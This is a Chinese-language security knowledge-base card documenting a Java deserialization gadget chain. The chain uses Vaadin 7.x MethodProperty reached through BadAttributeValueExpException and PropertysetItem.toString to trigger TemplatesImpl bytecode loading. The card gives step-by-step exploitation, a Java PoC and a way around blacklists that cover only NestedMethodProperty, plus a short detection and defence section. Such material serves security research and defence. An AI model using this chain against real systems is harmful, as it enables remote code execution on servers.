---
id: web-java-deser-vaadin-methodproperty-arbitrary-method-invoke
title: Vaadin MethodProperty#getValue 任意方法调用 gadget：替代 NestedMethodProperty，7 参构造直接指定 Method 触发 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization
technique: vaadin-methodproperty-arbitrary-method-invoke
tags:
- java
- deserialization
- vaadin
- gadget-chain
- methodproperty
- templatesimpl
- tostring-trigger
- reflection
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T15:09:45+08:00'
  notes: 已对照原文全文及12张图核对：MethodProperty#getValue=instance==null?null:getMethod.invoke(instance,getArgs)（图01）、2参构造initGetterMethod试get/is/are（图04/05）、string参数7参构造按方法名+返回类型匹配getMethods（图06）、Method参数7参构造直接赋值（图02/07）均与卡片一致；Way1/Way2 PoC与原文代码一致。与 web-java-deser-vaadin-propertysetitem-nestedmethodproperty-templatesimpl 同触发面不同gadget类（MethodProperty可调用任意方法/带参，类名不同可绕黑名单），dedup_review成立，保留。
url: /docs/web/java/deserialization/web-java-deser-vaadin-methodproperty-arbitrary-method-invoke/
draft: false
kb_aliases:
- MethodProperty getValue
- Vaadin MethodProperty 反序列化
- Vaadin 任意方法调用
- outputProperties TemplatesImpl
- PropertysetItem toString MethodProperty
- NestedMethodProperty 替代类
---

## 一句话结论

classpath 存在 Vaadin 7.x 时，除经典的 `NestedMethodProperty` 外，`com.vaadin.data.util.MethodProperty#getValue()` 同样处在 `PropertysetItem.toString → Property.getValue()` 这个反序列化触发面上，其实现是 `getMethod.invoke(instance, getArgs)`；`MethodProperty` 的 2 参构造按属性名解析 getter/is/are 方法，而带方法名或 Method 对象的构造函数不做 getter 限制、可直接指定任意方法——把 instance 设为 `TemplatesImpl`、getMethod 设为 `getOutputProperties` 即可复用原 Vaadin 链触发 translet 加载与命令执行，且类名与 `NestedMethodProperty` 不同，可绕过只按该类名做黑名单的过滤器。

## 原理

- **触发面不变**：`BadAttributeValueExpException.readObject` 对 `val` 调 `toString()`；`val` 反射写成 `PropertysetItem` 后，其 `toString()` 遍历属性 map 并逐个调用 `Property.getValue()`。把属性值设为 `MethodProperty` 即进入其 `getValue()`：
  ```java
  public T getValue() {
      return this.instance == null ? null : this.getMethod.invoke(this.instance, this.getArgs);
  }
  ```
  `instance`、`getMethod`、`getArgs` 都是 `MethodProperty` 的实例字段，构造时由攻击者传入，反序列化时直接还原。
- **2 参构造（等价单级 getter）**：`MethodProperty(Object instance, String beanPropertyName)` 取 `instance.getClass()`，把属性名首字母大写后经 `initGetterMethod` 依次尝试 `get<Name>`、`is<Name>`、`are<Name>`，再找同名 `set<Name>`；`getValue()` 即调用该 getter。`new MethodProperty<>(templates, "outputProperties")` 等价于 `templates.getOutputProperties()`。
- **4 参构造（方法名不受限）**：`MethodProperty(Class<?> type, Object instance, String getMethodName, String setMethodName)` 遍历 `instance.getClass().getMethods()`，按方法名与返回类型匹配后赋值 `getMethod`，不要求方法以 get/is/are 开头——可调用实例上的任意公开无参方法（例如把 `outputProperties` 写成其它 getter 之外的方法名），只要返回类型与 `type` 匹配。
- **7 参构造（直接给 Method 与参数）**：`MethodProperty(Class<?> type, Object instance, Method getMethod, Method setMethod, Object[] getArgs, Object[] setArgs, int setArgumentIndex)` 只校验 `getMethod != null`、参数数组非 null 等，随后直接 `this.getMethod = getMethod; this.instance = instance;`，不做归属/可见性检查；`getValue()` 会以 `instance` 为接收者、`getArgs` 为实参 `invoke` 该 Method，等于一次完全可控的反射方法调用。
- **为什么等于 RCE**：把 `TemplatesImpl` 填好 `_bytecodes` 后，任一变体最终调用 `getOutputProperties()` → `newTransformer()` → `defineTransletClasses()`，实例化攻击者构造的 `AbstractTranslet` 子类（静态块/构造器执行命令），与经典 `NestedMethodProperty` 链效果相同。
- **绕过意义**：防御方若只把 `NestedMethodProperty` 加入反序列化黑名单（或按该类的特征做检测），本类不在名单内即可继续打通同一 sink；且 7 参构造把「属性名解析」简化成「直接指定 Method」，构造 payload 更直接。

## 触发条件

- 目标存在 Java 原生反序列化入口，触发头 `BadAttributeValueExpException`（JDK 8 系可反射写 `val`）或其它对可控对象调用 `toString` 的入口。
- classpath 含 Vaadin 7.x（`vaadin-server`/`vaadin-shared`），提供 `PropertysetItem` 与 `MethodProperty`；版本升级到 Vaadin 8+ 后类路径/实现变化需另行确认。
- 反序列化过滤器未同时封禁 `PropertysetItem`/`MethodProperty`/`BadAttributeValueExpException`（只拦 `NestedMethodProperty`/`TemplatesImpl` 的黑名单不足以拦截本变体）。
- `TemplatesImpl._bytecodes` 可被 defineClass 加载（JDK 高版本需模块开放反射）。

## 利用步骤

1. 用 Javassist 构造 `AbstractTranslet` 子类，命令执行放在静态块，取 `toBytecode()`。
2. 反射设置 `TemplatesImpl._bytecodes`、`_name`，`_tfactory` 置 null。
3. 选择构造方式：
   - 方式一：`new MethodProperty<>(templates, "outputProperties")`（2 参，走 getter 解析）；
   - 方式二：取 `templates.getClass().getDeclaredMethod("getOutputProperties")`，用 7 参构造 `new MethodProperty<>(Properties.class, templates, getOutputProperties, null, new Object[0], new Object[0], -1)`（直接指定 Method 与空参数）。
4. `PropertysetItem.addItemProperty("任意id", methodProperty)`。
5. `new BadAttributeValueExpException("x")`，反射把 `val` 改成该 `PropertysetItem`，序列化后投递。
6. 反序列化时 `toString → getValue → getOutputProperties → translet 实例化`，命令执行；可换其它 getter/任意方法扩展利用。

## PoC

```java
TemplatesImpl templates = new TemplatesImpl();
setFieldValue(templates, "_bytecodes", new byte[][]{ makeTranslet() });
setFieldValue(templates, "_name", "test");
setFieldValue(templates, "_tfactory", null);

PropertysetItem item = new PropertysetItem();
// 方式一：按属性名调用 getter
item.addItemProperty("test", new MethodProperty<>(templates, "outputProperties"));

// 方式二：直接指定 Method（任意方法、可带参数）
// Method m = templates.getClass().getDeclaredMethod("getOutputProperties");
// item.addItemProperty("test",
//     new MethodProperty<>(Properties.class, templates, m, null, new Object[0], new Object[0], -1));

BadAttributeValueExpException ex = new BadAttributeValueExpException("test");
setFieldValue(ex, "val", item);
// serialize(ex) 并投递到 readObject 入口
```

`makeTranslet()` 用 ClassPool 生成继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的类并在 static 块执行 `Runtime.getRuntime().exec(...)` 后取 `toBytecode()`。

## 变体与关联

- **与经典链的关系**：[[web-java-deser-vaadin-propertysetitem-nestedmethodproperty-templatesimpl]] 使用 `NestedMethodProperty` 按点分属性名逐级解析 getter；本卡换成 `MethodProperty`，除 getter 外还支持按方法名匹配任意方法、以及 7 参构造直接传入 `Method` 与实参，属于同一触发面的新 gadget 类。
- **任意方法调用的扩展面**：任何「无参或参数可控、被调用即产生副作用」的实例方法都可作为 sink（如各类 `getConnection`、`getDataSource`、模板/脚本引擎方法），与业务 bean getter 桥接类思路相同。
- **同类同篇变体**：`TextFileProperty.getValue()` 以可控 `file` 字段 `new FileInputStream(file)` 读文件（原文仅提出可能性、未打通外带），不单独建卡；`J2EEConnectionPool` 的 DataSource 注入变体见 [[web-java-deser-vaadin-connectionpool-injected-datasource-getconnection]]。
- **边界**：`MethodProperty` 的反序列化字段名/构造行为随 Vaadin 版本变化；JDK 17 强封装下 `TemplatesImpl` 反射与 translet 定义受限；若过滤器做全量 Vaadin 包白名单，本类同样失效。

## 检测与防御

- 检测：反序列化流中出现 `com.vaadin.data.util.MethodProperty`、`PropertysetItem`、`BadAttributeValueExpException` 组合；`readObject` 栈上出现 `MethodProperty.getValue → Method.invoke → TemplatesImpl.getOutputProperties`；同一请求内 `Method.invoke` 密集调用且接收者为模板/框架内部对象。
- 防御：反序列化使用类白名单（`ObjectInputFilter`）而非仅黑名单，`NestedMethodProperty` 与 `MethodProperty` 一并拦截；反序列化入口限制来源与认证；移除不必要的 Vaadin 反序列化可达类；升级 JDK 保持模块封装。
